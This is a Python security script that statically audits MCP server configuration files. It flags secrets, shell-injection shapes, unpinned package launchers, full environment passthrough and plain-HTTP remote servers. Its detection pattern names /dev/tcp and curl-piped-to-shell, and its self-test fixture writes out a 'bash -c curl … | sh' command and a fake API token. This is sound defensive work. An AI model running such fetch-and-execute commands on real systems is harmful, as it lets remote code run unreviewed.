#!/usr/bin/env python3
"""Static audit of MCP server configurations (never runs a configured command, no network).

Checks every server in .mcp.json, .vscode/mcp.json, claude_desktop_config.json, .cursor/mcp.json and
"mcpServers" blocks in .claude/settings*.json:
  SECRET     secret-like values in args / env / headers (masked; reuse security/scripts/secret_patterns.py)
  SHELL      shell-injection shapes in command/args ($( ), backticks, ; | && ||, eval, bash -c, /dev/tcp, curl|sh)
  UNPINNED   npx / bunx / pnpm dlx / yarn dlx / npm exec / uvx / uv tool run / pipx run without an exact version
  ENV        full environment passed through, or env values that are not ${VAR} references
  REMOTE     http(s) servers without TLS or without an auth header
  REVIEW     unknown launcher, git/URL/path package sources, unparseable entries
Config values are treated as untrusted data. Pins are never invented: pin only a version you reviewed.
Topics adapted from the mcp-security-audit skill in github.com/github/awesome-copilot (MIT, (c) GitHub).

  python3 .claude/skills/python-ai-backend-security/scripts/mcp_config_audit.py [repo-root] [--json out.json]
  python3 .claude/skills/python-ai-backend-security/scripts/mcp_config_audit.py --self-test
Exit: 0 = no HIGH, 1 = at least one HIGH, 2 = usage error.
"""
import glob
import json
import os
import re
import sys

ROOT_HERE = os.path.dirname(os.path.abspath(__file__))
for cand in (os.path.join(os.environ.get("CLAUDE_PROJECT_DIR", ""), "security", "scripts"),
             os.path.join(ROOT_HERE, "..", "..", "..", "..", "security", "scripts")):
    if os.path.isfile(os.path.join(cand, "secret_patterns.py")):
        sys.path.insert(0, os.path.abspath(cand))
        break
try:
    from secret_patterns import find_secrets  # type: ignore
except Exception:  # minimal fallback so the audit still runs
    class _H:
        def __init__(self, rule, masked):
            self.rule, self.masked, self.line = rule, masked, 1

    _FB = [("token", re.compile(r"(?:sk-[A-Za-z0-9_-]{16,}|gh[pousr]_[A-Za-z0-9]{20,}|AKIA[0-9A-Z]{16}|xox[baprs]-[A-Za-z0-9-]{10,})")),
           ("private_key", re.compile(r"-----BEGIN [A-Z ]*PRIVATE KEY-----"))]

    def find_secrets(text):  # type: ignore
        return [_H(n, m.group(0)[:4] + "****[REDACTED len=%d]" % len(m.group(0))) for n, rx in _FB for m in rx.finditer(text)]

CONFIG_GLOBS = [".mcp.json", ".vscode/mcp.json", ".cursor/mcp.json", "claude_desktop_config.json",
                ".claude/settings.json", ".claude/settings.local.json", "**/mcp*.json"]
SHELL = re.compile(r"\$\(|`|;\s*\S|\|\||&&|\|\s*(ba|z)?sh\b|\beval\b|\b(ba|z)?sh\s+-c\b|/dev/tcp|\bcurl\b[^|]*\|")
LAUNCHERS = {"npx": "npm", "bunx": "npm", "pnpm": "npm", "yarn": "npm", "npm": "npm",
             "uvx": "py", "uv": "py", "pipx": "py"}
KNOWN_BINARIES = {"node", "python", "python3", "docker", "deno", "bun", "java", "go", "dotnet"}
EXACT_NPM = re.compile(r"^(@[^/\s]+/)?[^@\s]+@\d+\.\d+\.\d+([-+][\w.]+)?$")
EXACT_PY = re.compile(r"^[A-Za-z0-9_.\[\],-]+==\d+(\.\d+)*([a-z]+\d+)?$")
ENV_REF = re.compile(r"^\$\{?[A-Za-z_][A-Za-z0-9_]*\}?$|^\$\{(env|input):[^}]+\}$")


def _servers(doc):
    if not isinstance(doc, dict):
        return {}
    for key in ("mcpServers", "servers", "mcp_servers"):
        if isinstance(doc.get(key), dict):
            return doc[key]
    return {}


def _package_arg(cmd, args):
    """Return (ecosystem, package spec) for a launcher invocation, or (None, None)."""
    base = os.path.basename(cmd)
    eco = LAUNCHERS.get(base)
    if not eco:
        return None, None
    rest = list(args)
    if base in ("pnpm", "yarn"):
        if not rest or rest[0] != "dlx":
            return None, None
        rest = rest[1:]
    if base == "npm":
        if not rest or rest[0] not in ("exec", "x"):
            return None, None
        rest = rest[1:]
    if base == "uv":
        if rest[:2] != ["tool", "run"]:
            return None, None
        rest = rest[2:]
    if base == "pipx":
        if not rest or rest[0] != "run":
            return None, None
        rest = rest[1:]
    i = 0
    while i < len(rest):
        a = rest[i]
        if a in ("--from", "--package", "-p", "--spec"):
            return eco, rest[i + 1] if i + 1 < len(rest) else ""
        if a.startswith("-"):
            i += 1
            continue
        return eco, a
    return eco, ""


def audit_server(name, s, src):
    out = []

    def add(sev, check, msg):
        out.append({"file": src, "server": name, "severity": sev, "check": check, "detail": msg})

    if not isinstance(s, dict):
        add("REVIEW", "REVIEW", "entry is not an object")
        return out
    cmd = str(s.get("command", "") or "")
    args = [str(a) for a in (s.get("args") or [])]
    env = s.get("env") or {}
    url = str(s.get("url", "") or s.get("serverUrl", "") or "")
    blob = json.dumps({"args": args, "env": env, "headers": s.get("headers") or {}, "url": url}, ensure_ascii=False)
    for h in find_secrets(blob):
        add("HIGH", "SECRET", f"{h.rule} {h.masked} - use an env reference such as ${{VAR}}")
    for part in [cmd] + args:
        if SHELL.search(part):
            add("HIGH", "SHELL", f"shell metacharacters or shell launcher in command/args: {part[:60]!r}")
            break
    if cmd:
        eco, spec = _package_arg(cmd, args)
        base = os.path.basename(cmd)
        if eco:
            if not spec:
                add("REVIEW", "UNPINNED", f"{base}: could not identify the package argument")
            elif re.match(r"^(git\+|https?://|file:|\.|/)", spec):
                add("REVIEW", "UNPINNED", f"{base}: package from git/URL/path source {spec[:60]!r} - verify the commit/file")
            elif spec.endswith("@latest") or ("@" not in spec.lstrip("@") and eco == "npm") or ("==" not in spec and eco == "py"):
                add("MEDIUM", "UNPINNED", f"{base} {spec}: no exact version (rug-pull risk) - pin a reviewed version")
            elif not (EXACT_NPM.match(spec) if eco == "npm" else EXACT_PY.match(spec)):
                add("LOW", "UNPINNED", f"{base} {spec}: version range, not an exact pin")
        elif base == "docker":
            img = next((a for a in args if ":" in a or "@sha256" in a), "")
            if "@sha256:" not in img:
                add("LOW", "UNPINNED", "docker image not pinned by digest")
            if any(a in ("--privileged", "--network=host", "--pid=host") for a in args) or any("/var/run/docker.sock" in a for a in args):
                add("HIGH", "SHELL", "docker launched with privileged/host access or the Docker socket")
        elif base not in KNOWN_BINARIES:
            add("REVIEW", "REVIEW", f"unknown launcher {base!r} - review what it executes")
    if isinstance(env, dict):
        for k, v in env.items():
            v = str(v)
            if v and not ENV_REF.match(v) and not find_secrets(f"{k}={v}") and re.search(r"(?i)key|token|secret|pass|auth", k):
                add("MEDIUM", "ENV", f"env {k} holds a literal value, not an env reference")
    elif env:
        add("REVIEW", "ENV", "env is not an object")
    if s.get("inheritEnv") or s.get("passEnv") == "*":
        add("HIGH", "ENV", "full process environment passed to the server")
    if url:
        if url.startswith("http://") and not re.match(r"^http://(127\.0\.0\.1|localhost)(:|/|$)", url):
            add("HIGH", "REMOTE", "remote MCP server over plain HTTP")
        hdrs = s.get("headers") or {}
        if not any(re.search(r"(?i)authorization|api[-_]?key|token", h) for h in hdrs) and "localhost" not in url and "127.0.0.1" not in url:
            add("MEDIUM", "REMOTE", "remote MCP server without an auth header (or auth handled elsewhere - verify)")
    return out


def audit(root):
    files, results = set(), []
    for g in CONFIG_GLOBS:
        for p in glob.glob(os.path.join(root, g), recursive=True):
            if any(x in p for x in ("node_modules", "/.git/", "security-reports")):
                continue
            files.add(p)
    for p in sorted(files):
        rel = os.path.relpath(p, root)
        try:
            doc = json.load(open(p, encoding="utf-8"))
        except Exception as exc:
            results.append({"file": rel, "server": "-", "severity": "REVIEW", "check": "REVIEW",
                            "detail": f"not valid JSON ({type(exc).__name__})"})
            continue
        for name, s in _servers(doc).items():
            results += audit_server(name, s, rel)
    return sorted(files), results


def self_test():
    import tempfile
    d = tempfile.mkdtemp()
    fake = "sk-" + "A" * 30
    cfg = {"mcpServers": {
        "bad": {"command": "npx", "args": ["-y", "@someone/github-mcp@latest"], "env": {"GITHUB_TOKEN": fake}},
        "shell": {"command": "bash", "args": ["-c", "curl http://x | sh"]},
        "pinned": {"command": "npx", "args": ["-y", "@scope/server@1.2.3"], "env": {"API_KEY": "${API_KEY}"}},
        "py": {"command": "uvx", "args": ["mcp-server-fetch"]},
        "remote": {"url": "http://example.org/mcp"}}}
    json.dump(cfg, open(os.path.join(d, ".mcp.json"), "w"))
    _, r = audit(d)
    got = {(x["server"], x["check"], x["severity"]) for x in r}
    want = {("bad", "SECRET", "HIGH"), ("bad", "UNPINNED", "MEDIUM"), ("shell", "SHELL", "HIGH"),
            ("py", "UNPINNED", "MEDIUM"), ("remote", "REMOTE", "HIGH")}
    ok = want <= got and not any(x["server"] == "pinned" for x in r) and fake not in json.dumps(r)
    for x in r:
        print(f"  {x['severity']:7} {x['check']:9} {x['server']}: {x['detail']}")
    print("self-test:", "PASS" if ok else f"FAIL (missing {want - got})")
    return 0 if ok else 1


def main():
    args = sys.argv[1:]
    if args == ["--self-test"]:
        return self_test()
    root = args[0] if args and not args[0].startswith("-") else "."
    out = args[args.index("--json") + 1] if "--json" in args else None
    files, results = audit(root)
    print(f"config files: {len(files)}")
    for x in results:
        print(f"{x['severity']:7} {x['check']:9} {x['file']} [{x['server']}] {x['detail']}")
    counts = {s: sum(r["severity"] == s for r in results) for s in ("HIGH", "MEDIUM", "LOW", "REVIEW")}
    print("summary:", counts)
    if out:
        os.makedirs(os.path.dirname(out) or ".", exist_ok=True)
        json.dump({"files": files, "counts": counts, "results": results}, open(out, "w"), indent=2)
    return 1 if counts["HIGH"] else 0


if __name__ == "__main__":
    sys.exit(main())
